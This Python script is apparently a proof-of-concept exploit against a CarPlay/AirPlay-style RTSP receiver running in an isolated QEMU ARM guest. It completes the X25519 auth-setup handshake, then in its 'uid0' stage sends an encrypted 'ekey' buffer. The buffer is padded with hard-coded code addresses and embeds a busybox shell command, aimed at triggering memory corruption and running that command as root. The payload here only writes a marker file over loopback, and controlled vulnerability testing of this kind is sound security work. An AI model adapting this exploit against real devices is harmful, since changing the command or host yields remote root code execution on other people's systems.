#!/usr/bin/env python3
"""Bounded loopback-only CarPlay controls for the isolated WS02 ARM guest.

The UID-0 stage writes a marker inside the disposable guest. It cannot
select a network host; the guest builder pins the whole stock ZIP.
"""

import argparse
import hashlib
import plistlib
import socket
import struct

from cryptography.hazmat.primitives.asymmetric.x25519 import (
    X25519PrivateKey, X25519PublicKey,
)
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat


HOST = "127.0.0.1"
PORT = 27082


def exchange(sock: socket.socket, method: str, path: str, seq: int,
             body: bytes = b"", mime: str = "application/octet-stream") -> tuple[int, bytes]:
    header = (f"{method} {path} RTSP/1.0\r\n"
              f"CSeq: {seq}\r\n"
              f"Content-Type: {mime}\r\n"
              f"Content-Length: {len(body)}\r\n\r\n").encode("ascii")
    sock.sendall(header + body)
    data = bytearray()
    while b"\r\n\r\n" not in data:
        part = sock.recv(4096)
        if not part:
            return 0, bytes(data)
        data.extend(part)
        if len(data) > 32768:
            raise ValueError("RTSP header exceeds 32768 bytes")
    head, rest = bytes(data).split(b"\r\n\r\n", 1)
    try:
        status = int(head.split(b"\r\n", 1)[0].split()[1])
    except (IndexError, ValueError):
        status = -1
    length = 0
    for line in head.split(b"\r\n")[1:]:
        if line.lower().startswith(b"content-length:"):
            length = int(line.split(b":", 1)[1].strip())
    if length > 65536:
        raise ValueError("RTSP response exceeds 65536 bytes")
    response = bytearray(rest)
    while len(response) < length:
        part = sock.recv(min(4096, length - len(response)))
        if not part:
            break
        response.extend(part)
    return status, bytes(response[:length])


def authenticated(sock: socket.socket, stage: str) -> tuple[X25519PrivateKey, bytes]:
    private = (X25519PrivateKey.from_private_bytes(bytes(range(1, 33)))
               if stage == "uid0" else X25519PrivateKey.generate())
    public = private.public_key().public_bytes(Encoding.Raw, PublicFormat.Raw)
    status, auth = exchange(sock, "POST", "/auth-setup", 1, b"\x01" + public)
    print("AUTH_STATUS", status, "BODY_LEN", len(auth), flush=True)
    if status != 200 or len(auth) < 40:
        raise ValueError("auth control did not succeed")
    return private, auth


def encrypted_key(private: X25519PrivateKey, auth: bytes, plaintext: bytes) -> bytes:
    cert_length = struct.unpack_from(">I", auth, 32)[0]
    cursor = 36 + cert_length
    if cursor + 4 > len(auth):
        raise ValueError("short certificate")
    signature_length = struct.unpack_from(">I", auth, cursor)[0]
    cursor += 4
    if cursor + signature_length > len(auth):
        raise ValueError("short signature")
    signature = auth[cursor:cursor + signature_length]
    secret = private.exchange(X25519PublicKey.from_public_bytes(auth[:32]))
    key = hashlib.sha1(b"AES-KEY" + secret).digest()[:16]
    iv = hashlib.sha1(b"AES-IV" + secret).digest()[:16]
    cipher = Cipher(algorithms.AES(key), modes.CTR(iv)).encryptor()
    cipher.update(signature)
    return cipher.update(plaintext)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("stage", choices=("options", "auth", "setup16", "uid0"))
    args = parser.parse_args()
    with socket.create_connection((HOST, PORT), timeout=4) as sock:
        sock.settimeout(5)
        if args.stage == "options":
            status, body = exchange(sock, "OPTIONS", "*", 1)
            print("OPTIONS_STATUS", status, "BODY_LEN", len(body))
            return
        private, auth = authenticated(sock, args.stage)
        if args.stage == "auth":
            return
        if args.stage == "uid0":
            plaintext = bytearray(b"K" * 384)
            struct.pack_into("<I", plaintext, 188, 0x33AA4)
            struct.pack_into("<I", plaintext, 192, 0x33D08)
            struct.pack_into("<I", plaintext, 196, 0x4A723)
            command = b"/bin/busybox id >/tmp/a5650_marker\0"
            plaintext[212:212 + len(command)] = command
            plaintext = bytes(plaintext)
        else:
            plaintext = b"K" * 16
        encrypted = encrypted_key(private, auth, plaintext)
        print("PLAIN_SHA256", hashlib.sha256(plaintext).hexdigest(),
              "EKEY_SHA256", hashlib.sha256(encrypted).hexdigest(), flush=True)
        body = plistlib.dumps({"name": "QEMU_STOCK_ARM_MARKER" if args.stage == "uid0"
                                else "QEMU_CONTROL", "et": 16, "ekey": encrypted,
                                "eiv": b"\0" * 16}, fmt=plistlib.FMT_BINARY)
        try:
            status, reply = exchange(sock, "SETUP", "rtsp://0.0.0.0", 2,
                                     body, "application/x-apple-binary-plist")
            print("SETUP_STATUS", status, "BODY_LEN", len(reply), flush=True)
        except (ConnectionResetError, TimeoutError, socket.timeout) as error:
            print("SETUP_SOCKET_ERROR", type(error).__name__, flush=True)


if __name__ == "__main__":
    main()
